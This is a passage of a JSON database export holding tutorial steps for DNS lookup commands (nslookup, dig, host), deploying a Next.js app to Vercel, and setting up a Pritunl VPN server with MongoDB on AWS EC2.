    "_id": {
      "$oid": "673c4a3c5f22816a0e6d3b7f"
    },
    "type": "command",
    "asc_index": 3,
    "title": "",
    "value": "nslookup 192.168.1.1",
    "before_description": "* Query reverse DNS (resolve IP to domain):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:20:12.563Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:30:00.545Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4a485f22816a0e6d3b80"
    },
    "type": "command",
    "asc_index": 4,
    "title": "",
    "value": "nslookup",
    "before_description": "Interactive Mode\n\n* Enter interactive mode:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:20:24.213Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:30:04.824Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4a535f22816a0e6d3b81"
    },
    "type": "command",
    "asc_index": 5,
    "title": "",
    "value": "> example.com\n> set type=MX\n> example.com",
    "before_description": "Once in interactive mode, you can type queries directly:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:20:35.056Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:20:41.129Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4a645f22816a0e6d3b82"
    },
    "type": "command",
    "asc_index": 6,
    "title": "",
    "value": "exit",
    "before_description": "Exit interactive mode:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:20:52.167Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:20:52.167Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4a795f22816a0e6d3b83"
    },
    "type": "command",
    "asc_index": 7,
    "title": "2. dig (Domain Information Groper)",
    "value": "dig example.com",
    "before_description": "dig is a powerful and flexible DNS lookup utility that provides more detailed information compared to nslookup.\nBasic Usage\n\n* Query DNS for a domain:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:21:13.983Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:21:13.983Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4a865f22816a0e6d3b84"
    },
    "type": "command",
    "asc_index": 8,
    "title": "",
    "value": "dig example.com A       # Get A (Address) record\ndig example.com MX      # Get MX (Mail Exchange) records\ndig example.com TXT     # Get TXT records",
    "before_description": "* Query specific DNS record type:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:21:26.320Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:21:26.320Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4a925f22816a0e6d3b85"
    },
    "type": "command",
    "asc_index": 9,
    "title": "",
    "value": "dig -x 192.168.1.1",
    "before_description": "* Query reverse DNS (resolve IP to domain):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:21:38.688Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:21:38.688Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4a9d5f22816a0e6d3b86"
    },
    "type": "command",
    "asc_index": 10,
    "title": "",
    "value": "dig @8.8.8.8 example.com",
    "before_description": "* Query a specific DNS server:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:21:49.164Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:21:49.164Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4aaa5f22816a0e6d3b87"
    },
    "type": "command",
    "asc_index": 11,
    "title": "",
    "value": "dig example.com +noall +answer +authority +additional",
    "before_description": "Advanced Usage\n\n* Display additional information (e.g., authoritative nameservers, TTL):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:22:02.992Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:22:02.992Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4ab45f22816a0e6d3b88"
    },
    "type": "command",
    "asc_index": 12,
    "title": "",
    "value": "dig example.com +short",
    "before_description": "* Query DNS with +short (shortened output):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:22:12.971Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:22:12.971Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4abf5f22816a0e6d3b89"
    },
    "type": "command",
    "asc_index": 13,
    "title": "",
    "value": "dig example.com A MX TXT",
    "before_description": "* Query for multiple record types:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:22:23.219Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:22:23.219Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4ac85f22816a0e6d3b8a"
    },
    "type": "command",
    "asc_index": 14,
    "title": "",
    "value": "dig example.com +trace",
    "before_description": "* Trace the DNS resolution path:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:22:32.266Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:22:32.266Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4ad25f22816a0e6d3b8b"
    },
    "type": "command",
    "asc_index": 15,
    "title": "",
    "value": "dig example.com +stats",
    "before_description": "* Check DNS server’s response time:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:22:42.296Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:22:42.296Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4ae85f22816a0e6d3b8c"
    },
    "type": "command",
    "asc_index": 16,
    "title": "3. host",
    "value": "host example.com",
    "before_description": "host is another DNS lookup tool that simplifies DNS queries.\nBasic Usage\n\n* Query a domain:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:23:04.183Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:23:04.183Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4af55f22816a0e6d3b8d"
    },
    "type": "command",
    "asc_index": 17,
    "title": "",
    "value": "host -t A example.com   # Get A (Address) record\nhost -t MX example.com  # Get MX (Mail Exchange) records\nhost -t TXT example.com # Get TXT records",
    "before_description": "* Query for a specific record type:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:23:17.010Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:23:17.010Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4afe5f22816a0e6d3b8e"
    },
    "type": "command",
    "asc_index": 18,
    "title": "",
    "value": "host 192.168.1.1",
    "before_description": "* Reverse DNS lookup (resolve IP to domain):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:23:26.852Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:23:26.852Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4b095f22816a0e6d3b8f"
    },
    "type": "command",
    "asc_index": 19,
    "title": "",
    "value": "host example.com 8.8.8.8",
    "before_description": "* Query a specific DNS server:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:23:37.237Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:23:37.237Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4b145f22816a0e6d3b90"
    },
    "type": "command",
    "asc_index": 20,
    "title": "",
    "value": "host -t A -t MX example.com",
    "before_description": "Advanced Usage\n\n* Query multiple DNS record types:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:23:48.931Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:23:53.163Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4b5b5f22816a0e6d3b91"
    },
    "type": "text",
    "asc_index": 21,
    "title": "4. dig vs nslookup vs host",
    "value": "<div>\n<table>\n  <thead>\n    <tr>\n      <th>Feature</th>\n      <th>dig</th>\n      <th>host</th>\n      <th>nslookup</th>\n    </tr>\n  </thead>\n  <tbody>\n    <tr>\n      <td>Best For</td>\n      <td>Deep troubleshooting, DNSSEC, scripting</td>\n      <td>Fast, clean, one-line answers</td>\n      <td>Windows &amp; cross-platform checks</td>\n    </tr>\n    <tr>\n      <td>Output Style</td>\n      <td>Detailed raw DNS packet sections</td>\n      <td>Short, plain English sentences</td>\n      <td>Basic key-value format</td>\n    </tr>\n    <tr>\n      <td>Default OS Availability</td>\n      <td>Linux, macOS (requires install on Windows)</td>\n      <td>Linux, macOS (not on Windows)</td>\n      <td>Windows, Linux, macOS</td>\n    </tr>\n    <tr>\n      <td>Interactive Mode</td>\n      <td>No</td>\n      <td>No</td>\n      <td>Yes</td>\n    </tr>\n    <tr>\n      <td>Shows TTL &amp; Flags</td>\n      <td>Yes (by default)</td>\n      <td>Only with -v (verbose)</td>\n      <td>Only with debug flags</td>\n    </tr>\n  </tbody>\n</table>\n</div>\n",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:24:59.051Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T11:47:44.625Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4b715f22816a0e6d3b92"
    },
    "type": "command",
    "asc_index": 22,
    "title": "5. ping",
    "value": "ping example.com",
    "before_description": "While ping is not strictly a DNS tool, it uses DNS to resolve hostnames to IP addresses. You can use ping to test DNS resolution.\n\n* Ping a domain (tests DNS resolution and network):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:25:21.504Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:25:21.504Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4b7e5f22816a0e6d3b93"
    },
    "type": "command",
    "asc_index": 23,
    "title": "",
    "value": "ping 192.168.1.1",
    "before_description": "* Ping an IP address (skips DNS lookup):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:25:34.850Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:25:34.850Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4b935f22816a0e6d3b94"
    },
    "type": "command",
    "asc_index": 24,
    "title": "6. traceroute / tracert",
    "value": "traceroute example.com   # Linux/macOS\ntracert example.com      # Windows",
    "before_description": "traceroute (or tracert on Windows) traces the route packets take to reach a host, which can help diagnose DNS and network issues.\n* Trace the route to a domain:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:25:55.948Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:26:00.139Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4ba45f22816a0e6d3b95"
    },
    "type": "command",
    "asc_index": 25,
    "title": "",
    "value": "traceroute @8.8.8.8 example.com",
    "before_description": "Trace with a specific DNS server:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:26:12.171Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:26:12.171Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4bb65f22816a0e6d3b96"
    },
    "type": "command",
    "asc_index": 26,
    "title": "7. dig for DNSSEC",
    "value": "dig example.com +dnssec",
    "before_description": "You can use dig to check for DNSSEC (DNS Security Extensions) and verify the integrity of DNS records.\n\n* Check DNSSEC information:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:26:30.607Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:26:30.607Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4bc15f22816a0e6d3b97"
    },
    "type": "command",
    "asc_index": 27,
    "title": "",
    "value": "dig +dnssec example.com",
    "before_description": "* Verify DNSSEC signature:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:26:41.838Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:26:41.838Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4bd85f22816a0e6d3b98"
    },
    "type": "command",
    "asc_index": 28,
    "title": "8. dig for Checking Time-to-Live (TTL)",
    "value": "dig example.com",
    "before_description": "The TTL value indicates how long a DNS record is cached by a resolver. You can check it using dig.\n\n* Get TTL of a record:",
    "after_description": "The output will show the TTL in the section called ANSWER SECTION.",
    "createdAt": {
      "$date": "2024-11-19T08:27:04.626Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:27:04.626Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4bec5f22816a0e6d3b99"
    },
    "type": "command",
    "asc_index": 29,
    "title": "9. whois",
    "value": "whois example.com",
    "before_description": "whois is used to query the domain registration database for detailed information about a domain (including DNS servers).\n* Check domain registration details:",
    "after_description": "This will give you information such as domain owner, registrar, and nameservers.",
    "createdAt": {
      "$date": "2024-11-19T08:27:24.624Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:27:24.624Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4bfd5f22816a0e6d3b9a"
    },
    "type": "command",
    "asc_index": 30,
    "title": "10. dig for DNS Cache",
    "value": "dig +short example.com",
    "before_description": "If you want to check for cached DNS records or refresh them, dig provides some useful flags:\n\n* Check cached DNS record (check local DNS cache):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:27:41.846Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:27:41.846Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4c115f22816a0e6d3b9b"
    },
    "type": "command",
    "asc_index": 31,
    "title": "",
    "value": "sudo systemctl restart nscd     # For systems using nscd\nsudo systemctl restart systemd-resolved  # For systems using systemd-resolved",
    "before_description": "* Flush DNS cache (on Linux/macOS):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:28:01.779Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:28:01.779Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4c1f5f22816a0e6d3b9c"
    },
    "type": "command",
    "asc_index": 32,
    "title": "",
    "value": "ipconfig /flushdns",
    "before_description": "On Windows:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:28:15.902Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:28:15.902Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4c505f22816a0e6d3b9d"
    },
    "type": "command",
    "asc_index": 33,
    "title": "Summary of Useful Commands",
    "value": "nslookup example.com\t#Query DNS for a domain\ndig example.com\t#Query DNS for a domain\nhost example.com\t#Query DNS for a domain\nnslookup -type=A example.com\t#Query A record for a domain\ndig @8.8.8.8 example.com\t#Query DNS server directly (e.g., Google DNS)\ndig example.com +trace\t#Trace DNS resolution path\nhost -t MX example.com\t#Query MX (Mail Exchange) record\nping example.com\t#Test DNS resolution and network connectivity\ntraceroute example.com\t#Trace the route to a domain\nwhois example.com\t#Get domain registration details",
    "before_description": "",
    "after_description": "This cheat sheet should help you with DNS querying and troubleshooting.",
    "createdAt": {
      "$date": "2024-11-19T08:29:04.732Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:29:25.914Z"
    }
  },
  {
    "_id": {
      "$oid": "673cb94d5f22816a0e6d3b9e"
    },
    "type": "command",
    "asc_index": 0,
    "title": "Step 1: Prepare Your Next.js Project",
    "value": "npx create-next-app@latest my-next-app\ncd my-next-app",
    "before_description": "Make sure your Next.js project is ready for deployment.\n\n1.1 Initialize a Next.js app (if you haven't already):",
    "after_description": null,
    "createdAt": {
      "$date": "2024-11-19T16:14:05.161Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T16:14:05.161Z"
    }
  },
  {
    "_id": {
      "$oid": "673cb9755f22816a0e6d3b9f"
    },
    "type": "command",
    "asc_index": 1,
    "title": "",
    "value": "npm run dev",
    "before_description": "1.2 Build your application locally (optional): It's a good idea to ensure everything is working before deploying:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T16:14:45.220Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T16:14:45.220Z"
    }
  },
  {
    "_id": {
      "$oid": "673cb9a05f22816a0e6d3ba0"
    },
    "type": "text",
    "asc_index": 2,
    "title": "Step 2: Set Up a Vercel Account",
    "value": "you can sign up at https://vercel.com/signup.",
    "before_description": "Create a Vercel Account: If you don’t have a Vercel account.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T16:15:28.274Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T17:43:14.710Z"
    }
  },
  {
    "_id": {
      "$oid": "673cce6b5f22816a0e6d3ba1"
    },
    "type": "image",
    "asc_index": 3,
    "title": "Step 3: Setup Project",
    "value": "1732038228525-choose-add-new.jpg",
    "before_description": "choose Project from Add New drop down. ",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T17:44:11.975Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T17:44:11.975Z"
    }
  },
  {
    "_id": {
      "$oid": "673ccf975f22816a0e6d3ba2"
    },
    "type": "image",
    "asc_index": 4,
    "title": "Step 4: Adjust Github App Permission",
    "value": "1732038548481-adjust-github-app-permissions.png",
    "before_description": "Adjust Github App Permission or choose existing one.\nI believe we have to link with our github account for the first time. ",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T17:49:11.265Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T17:49:11.265Z"
    }
  },
  {
    "_id": {
      "$oid": "673cd0075f22816a0e6d3ba3"
    },
    "type": "image",
    "asc_index": 5,
    "title": "Step 5: Modify Environment Variable",
    "value": "1732038626681-new-project.jpg",
    "before_description": "",
    "after_description": "then click Deploy",
    "createdAt": {
      "$date": "2024-11-19T17:51:03.800Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T17:51:14.694Z"
    }
  },
  {
    "_id": {
      "$oid": "673cd0635f22816a0e6d3ba4"
    },
    "type": "image",
    "asc_index": 6,
    "title": "",
    "value": "1732038717632-deploying-app.jpg",
    "before_description": "we perhaps need to wait a moment.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T17:52:35.232Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T17:52:35.232Z"
    }
  },
  {
    "_id": {
      "$oid": "673cd0c25f22816a0e6d3ba5"
    },
    "type": "image",
    "asc_index": 7,
    "title": "",
    "value": "1732038780192-deployment-done.jpg",
    "before_description": "We will see our home page of the app with the Congratulations message like the following img.",
    "after_description": "click Continue to Dashboard button.",
    "createdAt": {
      "$date": "2024-11-19T17:54:10.221Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T17:54:10.221Z"
    }
  },
  {
    "_id": {
      "$oid": "673cd14c5f22816a0e6d3ba6"
    },
    "type": "image",
    "asc_index": 8,
    "title": "",
    "value": "1732038905514-dashboard.jpg",
    "before_description": "Deployment is done. so we can visit to our site that provided by Vercel. \nhttps://search-pokemon-wwpj-evskfvo3h-applixs-projects.vercel.app/",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T17:56:28.746Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T17:56:28.746Z"
    }
  },
  {
    "_id": {
      "$oid": "673cd1b05f22816a0e6d3ba7"
    },
    "type": "image",
    "asc_index": 9,
    "title": "Step 6: Domain Setup",
    "value": "1732039234881-put-your-website.jpg",
    "before_description": "click the domains from above picture then we will reach to the following page. \nclick edit",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T17:58:08.849Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T18:00:37.991Z"
    }
  },
  {
    "_id": {
      "$oid": "673cd2ab5f22816a0e6d3ba8"
    },
    "type": "image",
    "asc_index": 10,
    "title": "",
    "value": "1732039316644-setup-domain-done.jpg",
    "before_description": "",
    "after_description": "hit the \"add\"",
    "createdAt": {
      "$date": "2024-11-19T18:02:19.414Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T18:02:19.414Z"
    }
  },
  {
    "_id": {
      "$oid": "673cd3475f22816a0e6d3ba9"
    },
    "type": "image",
    "asc_index": 11,
    "title": "",
    "value": "1732039438056-arecord.jpg",
    "before_description": "We will have ip of the our app. \ncopy ip and point it from your hosting.",
    "after_description": "we can say it is done. \nif you wish to enable name server on vercel. you can. \nfor more information please visit to there https://vercel.com/docs/projects/domains/add-a-domain",
    "createdAt": {
      "$date": "2024-11-19T18:04:55.159Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T18:07:43.404Z"
    }
  },
  {
    "_id": {
      "$oid": "673cd3b85f22816a0e6d3baa"
    },
    "type": "text",
    "asc_index": 12,
    "title": "",
    "value": "Thank you ;)",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T18:06:48.514Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T18:06:48.514Z"
    }
  },
  {
    "_id": {
      "$oid": "673f6f3a53aa5ad81e0bda1b"
    },
    "type": "image",
    "asc_index": 0,
    "title": "Step 1: Set up an EC2 instance on AWS",
    "value": "1732210486021-Launch-Instances.png",
    "before_description": "(1) Log in to AWS Management Console:<ul></li>Go to the AWS Management Console.</li></ul>\n(2) Launch a new EC2 instance:</h4><ul><li>From the EC2 Dashboard, click on Launch Instance.</li></ul>",
    "after_description": null,
    "createdAt": {
      "$date": "2024-11-21T17:34:50.676Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T17:37:25.374Z"
    }
  },
  {
    "_id": {
      "$oid": "673f720053aa5ad81e0bda1c"
    },
    "type": "image",
    "asc_index": 1,
    "title": "",
    "value": "1732211133788-launch-an-instance-choose-name-image.png",
    "before_description": "(3) Launch an instance (Setup the Instance)<ul><li> Choose the Amazon Linux 2023 AMI (Amazon Machine Image).</li><li>Choose an instance type (e.g., t2.micro if you're eligible for the free tier).</li><li>Configure instance details as needed.</li><li>For Storage, the default 8GB should suffice unless you need more.</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T17:46:40.072Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T17:46:40.072Z"
    }
  },
  {
    "_id": {
      "$oid": "673f72b853aa5ad81e0bda1d"
    },
    "type": "image",
    "asc_index": 2,
    "title": "",
    "value": "1732211375695-choose-instance-type.png",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T17:49:44.276Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T17:49:44.276Z"
    }
  },
  {
    "_id": {
      "$oid": "673f751553aa5ad81e0bda1e"
    },
    "type": "image",
    "asc_index": 3,
    "title": "",
    "value": "1732300053733-launch-instance.png",
    "before_description": "<ul><li>Allow SSH (port 22) for remote access (optional, but recommended).</li><li>Allow HTTP (port 80) and HTTPS (port 443) for Pritunl's web interface.</li><li>Allow UDP 1194 for OpenVPN (used by Pritunl).</li></ul> <li>Review and Launch the instance.</li></ul>\nthe following pic is for the our security group.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T17:59:49.411Z"
    },
    "updatedAt": {
      "$date": "2024-11-22T18:27:36.313Z"
    }
  },
  {
    "_id": {
      "$oid": "673f765153aa5ad81e0bda1f"
    },
    "type": "command",
    "asc_index": 4,
    "title": "Step 2: Connect to your EC2 instance via SSH",
    "value": "ssh -i ~/path/yourkey.pem ec2-user@your-ec2-ip",
    "before_description": "<ul><li>Get the Public IP of your EC2 instance from the EC2 Dashboard.<li>SSH into your EC2 instance:<ul><li>On your local machine, open a terminal and run the following command, replacing your-key.pem with your private key and ec2-user@your-ec2-ip with your instance's IP address:</li></ul></li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T18:05:05.644Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T18:07:52.653Z"
    }
  },
  {
    "_id": {
      "$oid": "673f771553aa5ad81e0bda20"
    },
    "type": "command",
    "asc_index": 5,
    "title": "Step 3: Update your EC2 instance",
    "value": "sudo yum update -y",
    "before_description": "Once connected, update your instance to ensure you have the latest packages:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T18:08:21.830Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T18:08:21.830Z"
    }
  },
  {
    "_id": {
      "$oid": "673f773953aa5ad81e0bda21"
    },
    "type": "command",
    "asc_index": 6,
    "title": "Step 4: Install Pritunl dependencies",
    "value": "sudo yum install -y wget curl gnupg2",
    "before_description": "To install Pritunl on Amazon Linux 2023, you need to install a few dependencies:\n(1) Install wget, curl, and other required tools:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T18:08:57.221Z"
    },
    "updatedAt": {
      "$date": "2024-11-22T18:52:19.282Z"
    },
    "deletedAt": {
      "$date": "2024-11-22T18:52:19.282Z"
    }
  },
  {
    "_id": {
      "$oid": "673f777653aa5ad81e0bda22"
    },
    "type": "command",
    "asc_index": 7,
    "title": "",
    "value": "sudo tee /etc/yum.repos.d/mongodb-org-6.0.repo<<EOF\n[mongodb-org-6.0]\nname=MongoDB Repository\nbaseurl=https://repo.mongodb.org/yum/amazon/2023/mongodb-org/6.0/x86_64/\ngpgcheck=1\nenabled=1\ngpgkey=https://www.mongodb.org/static/pgp/server-6.0.asc\nEOF",
    "before_description": "(2) Install MongoDB (Pritunl requires MongoDB for its backend):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T18:09:58.538Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T18:09:58.538Z"
    }
  },
  {
    "_id": {
      "$oid": "673f778753aa5ad81e0bda23"
    },
    "type": "command",
    "asc_index": 8,
    "title": "",
    "value": "sudo yum install -y mongodb-org",
    "before_description": "Then install MongoDB:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T18:10:15.182Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T18:10:15.182Z"
    }
  },
  {
    "_id": {
      "$oid": "673f77b553aa5ad81e0bda24"
    },
    "type": "command",
    "asc_index": 9,
    "title": "Step 5: Install Pritunl",
    "value": "sudo tee /etc/yum.repos.d/pritunl.repo << EOF\n[pritunl]\nname=Pritunl Repository\nbaseurl=https://repo.pritunl.com/unstable/yum/amazonlinux/2023/\ngpgcheck=1\nenabled=1\ngpgkey=https://raw.githubusercontent.com/pritunl/pgp/master/pritunl_repo_pub.asc\nEOF",
    "before_description": "Add Pritunl's repository:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T18:11:01.223Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T18:40:17.255Z"
    }
  },
  {
    "_id": {
      "$oid": "673f77be53aa5ad81e0bda25"
    },
    "type": "command",
    "asc_index": 10,
    "title": "",
    "value": "sudo dnf -y install pritunl wireguard-tools\nsudo systemctl enable pritunl\nsudo systemctl start pritunl",
    "before_description": "Install Pritunl:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T18:11:10.797Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T18:41:51.635Z"
    }
  },
  {
    "_id": {
      "$oid": "673f77d853aa5ad81e0bda26"
    },
    "type": "command",
    "asc_index": 11,
    "title": "Step 6: Start and enable MongoDB",
    "value": "sudo systemctl start mongod\nsudo systemctl enable mongod",
    "before_description": "Pritunl needs MongoDB running, so start and enable the MongoDB service:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T18:11:36.075Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T18:11:36.075Z"
    }
  },
  {
    "_id": {
      "$oid": "673f77df53aa5ad81e0bda27"
    },
    "type": "command",
    "asc_index": 12,
    "title": "OR all in one",
    "value": "sudo tee /etc/yum.repos.d/pritunl.repo << EOF\n[pritunl]\nname=Pritunl Repository\nbaseurl=https://repo.pritunl.com/unstable/yum/amazonlinux/2023/\ngpgcheck=1\nenabled=1\ngpgkey=https://raw.githubusercontent.com/pritunl/pgp/master/pritunl_repo_pub.asc\nEOF\n\nsudo tee /etc/yum.repos.d/mongodb-org-7.0.repo << EOF\n[mongodb-org-7.0]\nname=MongoDB Repository\nbaseurl=https://repo.mongodb.org/yum/amazon/2023/mongodb-org/7.0/x86_64/\ngpgcheck=1\nenabled=1\ngpgkey=https://www.mongodb.org/static/pgp/server-7.0.asc\nEOF\n\nsudo dnf -y install pritunl mongodb-org wireguard-tools\nsudo systemctl enable mongod pritunl\nsudo systemctl start mongod pritunl",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T18:11:43.928Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T18:42:52.034Z"
    }
  },
  {
    "_id": {
      "$oid": "673f82a453aa5ad81e0bda28"
    },
    "type": "image",
    "asc_index": 13,
    "title": "Step 7: Access Pritunl Web Interface",
    "value": "1732215456389-Access-Pritunl-Web-Interface.png",
    "before_description": "(1) Find your EC2 instance's public IP (if you haven't already).\n(2) Open a web browser and go to the following URL (replace your-ec2-ip with your actual EC2 instance IP):\nhttps://your-ec2-ip",
    "after_description": "(3) You will get a SSL certificate warning because it’s a self-signed certificate (it’s fine for testing, just proceed).\n(4)Pritunl will ask for a setup key on the first login. To get the setup key, run the following on your EC2 instance:",
    "createdAt": {
      "$date": "2024-11-21T18:57:40.671Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T18:58:05.766Z"
    }
  },
  {
    "_id": {
      "$oid": "673f82ca53aa5ad81e0bda29"
    },
    "type": "command",
    "asc_index": 14,
    "title": "",
    "value": "sudo pritunl setup-key",
    "before_description": "",
    "after_description": "This will output a setup key. Copy it.\nEnter the setup key in the web interface to complete the initial setup.",
    "createdAt": {
      "$date": "2024-11-21T18:58:18.745Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T18:59:58.670Z"
    }
  },
  {
    "_id": {
      "$oid": "673f836053aa5ad81e0bda2a"
    },
    "type": "command",
    "asc_index": 15,
    "title": " pritunl default-password",
    "value": "sudo pritunl default-password",
    "before_description": "go back to terminal of instance and execute the following command. ",
    "after_description": "it will generate as\nAdministrator default password:\n  username: \"pritunl\"\n  password: \"0f9jJfh1hif4\"",
    "createdAt": {
      "$date": "2024-11-21T19:00:48.730Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T19:02:49.505Z"
    }
  },
  {
    "_id": {
      "$oid": "673f83ed53aa5ad81e0bda2b"
    },
    "type": "image",
    "asc_index": 16,
    "title": "",
    "value": "1732215676754-default-password.png",
    "before_description": "put the user name and password that we generated above",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T19:03:09.009Z"
    },
    "updatedAt": {
      "$date": "2024-11-21T19:03:09.009Z"
    }
  },
  {
    "_id": {
      "$oid": "673f84ae53aa5ad81e0bda2c"
    },
    "type": "text",
    "asc_index": 17,
